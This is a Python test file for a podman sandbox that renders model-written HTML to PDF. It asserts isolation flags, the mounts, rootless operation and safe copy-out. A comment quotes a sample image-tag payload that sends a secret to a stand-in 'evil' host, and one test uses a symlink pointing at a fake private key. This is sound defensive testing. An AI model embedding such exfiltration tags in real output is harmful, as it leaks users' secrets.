"""The cloud plane's browser backend: model-written HTML rendered INSIDE the cage
(GENERAL_CHAT_SPLIT_PLAN Phase 4C).

No podman here — every test reads the argv we would run, or drives the copy-out over a
fake /out. The hardening flags are asserted one by one because this is the phase whose
input is written by a model: `podman run` is the whole boundary, and a flag that quietly
stops being emitted looks exactly like one that is.

Run from services/backend/:
    python3 -m pytest devtools/cage/tests/test_browser_cage.py
or through the gate:
    bash infra/scripts/backend_tests.sh devtools
"""

import os
import shutil
import tempfile
import unittest
from unittest import mock

from llm_core import browser as seam

from .. import browser as cage_browser
from ..types import CageError


class FakeProc:
    def __init__(self, returncode=0, stderr=''):
        self.returncode = returncode
        self.stderr = stderr
        self.stdout = ''


class TheContainerIsTheBoundary(unittest.TestCase):
    def setUp(self):
        self.argv = cage_browser.CageBrowser().build_podman_argv('/in', '/out')

    def _pairs(self, flag):
        return [self.argv[i + 1] for i, a in enumerate(self.argv) if a == flag]

    def test_every_hardening_flag_the_other_phases_carry_is_here_too(self):
        for flag in ('--rm', '--cap-drop=ALL', '--security-opt=no-new-privileges', '--read-only'):
            self.assertIn(flag, self.argv, flag)
        self.assertTrue(any(a.startswith('/tmp:rw,size=') for a in self.argv), 'no sized /tmp')

    def test_the_page_can_reach_nothing_because_the_netns_has_no_route_and_no_dns(self):
        # The SAME network the capture phase uses — an internal podman network with no
        # default route and no resolver, so `<img src=http://evil/?secret>` is not a policy
        # decision, it is an unreachable address.
        self.assertIn('--dns=none', self.argv)
        self.assertIn(cage_browser.CageBrowser().network_policy.isolated_network, self.argv)

    def test_nothing_of_the_customer_or_of_varic_is_mounted(self):
        # A render needs one HTML file. No checkout, no work volume, no spec: a page that
        # escapes the browser still has nothing on the filesystem worth reading.
        mounts = self._pairs('--volume')
        self.assertEqual(sorted(mounts), ['/in:/in:ro', '/out:/out:rw'])

    def test_it_is_bounded_in_time_pids_memory_and_cpu(self):
        self.assertEqual(self._pairs('--timeout'), [str(cage_browser.RENDER_WALL_S)])
        self.assertTrue(self._pairs('--pids-limit'))
        self.assertTrue(self._pairs('--memory'))
        self.assertTrue(self._pairs('--cpus'))

    def test_it_runs_the_render_phase_of_the_one_entrypoint(self):
        self.assertEqual(
            self.argv[-6:],
            [
                cage_browser.CageBrowser().image,
                'python',
                '-m',
                'devtools.cage.cage_entrypoint',
                '--phase',
                'render',
            ],
        )

    def test_it_carries_no_environment_at_all(self):
        # The other phases pass a scrubbed whitelist because customer code needs a toolchain.
        # This one runs OUR renderer on OUR image, so the honest env is none: nothing to scrub.
        self.assertEqual(self._pairs('-e'), [])


class WhenThereIsNoPodmanItSaysSoRatherThanFailing(unittest.TestCase):
    def test_available_is_false_without_the_binary(self):
        with mock.patch.object(shutil, 'which', return_value=None):
            self.assertFalse(cage_browser.CageBrowser().available())

    def test_available_is_false_as_root_because_the_userns_boundary_would_be_void(self):
        with (
            mock.patch.object(shutil, 'which', return_value='/usr/bin/podman'),
            mock.patch.object(os, 'geteuid', return_value=0),
        ):
            self.assertFalse(cage_browser.CageBrowser().available())

    def test_available_is_true_rootless_with_podman(self):
        with (
            mock.patch.object(shutil, 'which', return_value='/usr/bin/podman'),
            mock.patch.object(os, 'geteuid', return_value=501),
        ):
            self.assertTrue(cage_browser.CageBrowser().available())


class TheCopyOutIsHostile(unittest.TestCase):
    """/out is attacker-controlled the moment a page escapes the browser, so the host reads
    a HOST-DERIVED name, resolves it, and refuses anything that leaves the directory — the
    same discipline `podman._read_result` keeps for a screenshot."""

    def setUp(self):
        self.out = tempfile.mkdtemp(prefix='render-out-')
        self.addCleanup(shutil.rmtree, self.out, ignore_errors=True)

    def _read(self):
        return cage_browser.CageBrowser()._read_pdf(self.out)

    def test_the_pdf_the_render_wrote_is_read(self):
        with open(os.path.join(self.out, cage_browser.PDF_NAME), 'wb') as f:
            f.write(b'%PDF-1.4 hello')
        self.assertEqual(self._read(), b'%PDF-1.4 hello')

    def test_a_symlink_out_of_the_directory_is_never_followed(self):
        secret = tempfile.NamedTemporaryFile(delete=False, suffix='.pem')
        secret.write(b'-----BEGIN PRIVATE KEY-----')
        secret.close()
        self.addCleanup(os.unlink, secret.name)
        os.symlink(secret.name, os.path.join(self.out, cage_browser.PDF_NAME))
        with self.assertRaises(CageError) as caught:
            self._read()
        self.assertIn('outside', str(caught.exception))

    def test_no_pdf_at_all_is_a_named_failure_not_an_empty_file(self):
        with self.assertRaises(CageError):
            self._read()

    def test_a_pdf_larger_than_a_chat_answer_can_carry_is_refused_by_size(self):
        from llm_core import outputs

        with open(os.path.join(self.out, cage_browser.PDF_NAME), 'wb') as f:
            f.write(b'%PDF' + b'x' * outputs.MAX_BYTES)
        with self.assertRaises(CageError) as caught:
            self._read()
        self.assertIn('MB', str(caught.exception))


class TheRenderRunsAndItsFailuresAreReadable(unittest.TestCase):
    def _render(self, proc, out_writer=None):
        back = cage_browser.CageBrowser()

        def run(argv, timeout):
            if out_writer:
                out_dir = [argv[i + 1] for i, a in enumerate(argv) if a == '--volume'][1]
                out_writer(out_dir.split(':')[0])
            return proc

        with mock.patch.object(back, '_run', run):
            return back.render_pdf('<h1>hi</h1>')

    def test_a_successful_run_hands_back_the_bytes(self):
        def wrote(out_dir):
            with open(os.path.join(out_dir, cage_browser.PDF_NAME), 'wb') as f:
                f.write(b'%PDF-1.4 caged')

        self.assertEqual(self._render(FakeProc(), wrote), b'%PDF-1.4 caged')

    def test_a_container_that_never_completed_is_named_by_its_exit_code(self):
        with self.assertRaises(CageError) as caught:
            self._render(FakeProc(returncode=137, stderr='OOMKilled'))
        self.assertIn('137', str(caught.exception))

    def test_the_temporary_directories_do_not_survive_the_render(self):
        seen = {}

        def wrote(out_dir):
            seen['out'] = out_dir
            with open(os.path.join(out_dir, cage_browser.PDF_NAME), 'wb') as f:
                f.write(b'%PDF-1.4')

        self._render(FakeProc(), wrote)
        self.assertFalse(os.path.exists(seen['out']), 'the render left a directory behind')


class TheCloudPlaneRegistersItAtAppReady(unittest.TestCase):
    def test_the_cage_is_the_isolated_backend_the_seam_prefers(self):
        # `devtools.apps.DevtoolsConfig.ready` has run by the time a test imports Django.
        [cage] = [b for b in seam.backends() if b.name == 'cage']
        self.assertTrue(cage.isolated)
        self.assertIs(seam.backends()[0], cage, 'the in-process browser outranked the cage')


if __name__ == '__main__':
    unittest.main()
